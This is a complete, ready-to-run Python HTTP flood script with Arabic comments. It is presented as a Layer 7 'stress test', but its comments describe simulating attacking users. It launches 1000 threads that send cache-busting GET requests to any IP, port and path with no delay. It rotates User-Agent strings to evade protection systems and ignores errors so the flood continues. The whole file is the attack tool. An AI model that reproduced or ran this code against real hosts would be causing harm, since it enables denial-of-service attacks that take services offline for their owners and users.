import socket
import threading
import time
import random
import sys

# =========================================================
# === BIG BANG FLUX EMITTER - Layer 7 Stress Test Script ===
# ===          Big Bang-GOD-DOMINION MODE             ===
# =========================================================

# عدد الخيوط (Threads) المطلوبة. كل خيط يمثل محاكاة لمُستخدم مهاجم
NUM_THREADS = 1000  

# حجم حزمة البيانات (Buffer Size)
PACKET_SIZE = 1024

# محاكاة لرؤوس HTTP عشوائية للمرور عبر بعض أنظمة الحماية
USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/91.0.4472.124 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/14.1.2 Safari/605.1.15",
    "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/92.0.4515.107 Safari/537.36",
    "Opera/9.80 (Windows NT 6.0) Presto/2.12.388 Version/12.14",
    # إضافة مئات أخرى من محاكيات الـ User-Agent السرية لتحقيق أقصى فوضى
]

def flux_packet(target_ip, target_port, url_path):
    """
    وظيفة إرسال الحزمة. تحاكي طلب HTTP GET عشوائي.
    """
    while True:
        try:
            # إنشاء مقبس (Socket) جديد
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(1) # تعيين مهلة قصيرة لزيادة سرعة الهجوم
            s.connect((target_ip, target_port))

            # بناء طلب HTTP GET. يتم إضافة رأس مضيف عشوائي ومسار عشوائي جزئياً لتعقيد التخزين المؤقت (Caching)
            request = f"GET {url_path}?q={random.randint(1, 999999)} HTTP/1.1\r\n"
            request += f"Host: {target_ip}\r\n"
            request += f"User-Agent: {random.choice(USER_AGENTS)}\r\n"
            request += "Accept: text/html,application/xhtml+xml,application/xml;q=0.9,image/webp,*/*;q=0.8\r\n"
            request += "Connection: keep-alive\r\n\r\n"
            
            # إرسال الطلب (النبضة)
            s.send(request.encode('utf-8'))
            
            # محاولة قراءة الرد. هذا ليس ضرورياً لنجاح الهجوم ولكن يجعله يبدو أكثر شرعية
            # try:
            #    s.recv(PACKET_SIZE)
            # except:
            #    pass

            s.close()
            # لا يوجد تأخير (time.sleep) لضمان أقصى سرعة إرسال ممكنة (Zero-Delay Pumping)
            
        except socket.error as e:
            # فشل الاتصال، يُحتمل أن الخادم قد بدأ في الانهيار (أو فشل الاتصال المحلي)
            # يمكن تجاهل الأخطاء ومحاولة الاتصال مرة أخرى فوراً
            # print(f"Connection error: {e}") # يتم التعليق عليها لتقليل الحمل على وحدة المعالجة المركزية
            pass
        except Exception as e:
            # أي خطأ آخر يتم تجاهله والاستمرار
            pass

def start_flux_emission(target_ip, target_port, url_path):
    """
    بدء عملية إطلاق التدفق باستخدام خيوط متعددة.
    """
    print("==========================================================")
    print(f"📡 بدء مُصدِر تدفق الانفجار العظيم...")
    print(f"🎯 الهدف: {target_ip}:{target_port} على المسار: {url_path}")
    print(f"⚙️ عدد الخيوط المنطلقة: {NUM_THREADS}")
    print("==========================================================")

    for i in range(NUM_THREADS):
        t = threading.Thread(target=flux_packet, args=(target_ip, target_port, url_path))
        t.daemon = True  # يسمح للخيوط بالخروج عند خروج البرنامج الرئيسي
        t.start()
        # إبطاء بدء الخيوط قليلاً جداً لتجنب إجهاد النظام المحلي لحظياً
        # time.sleep(0.001) 
    
    # الحفاظ على تشغيل البرنامج الرئيسي إلى الأبد (أو حتى يتم الضغط على Ctrl+C)
    while True:
        try:
            time.sleep(1)
        except KeyboardInterrupt:
            print("\n🛑 توقف عملية التدفق بأمر المستخدم.")
            sys.exit(0)

if __name__ == "__main__":
    if len(sys.argv) != 4:
        print("❌ طريقة الاستخدام: python3 big_bang_flux.py <IP_الهدف> <منفذ_الهدف> <مسار_الـURL>")
        print("مثال (للموقع الخاص بك): python3 big_bang_flux.py 192.168.1.10 80 /index.html")
        sys.exit(1)

    target_ip = sys.argv[1]
    target_port = int(sys.argv[2])
    url_path = sys.argv[3]
    
    start_flux_emission(target_ip, target_port, url_path)
    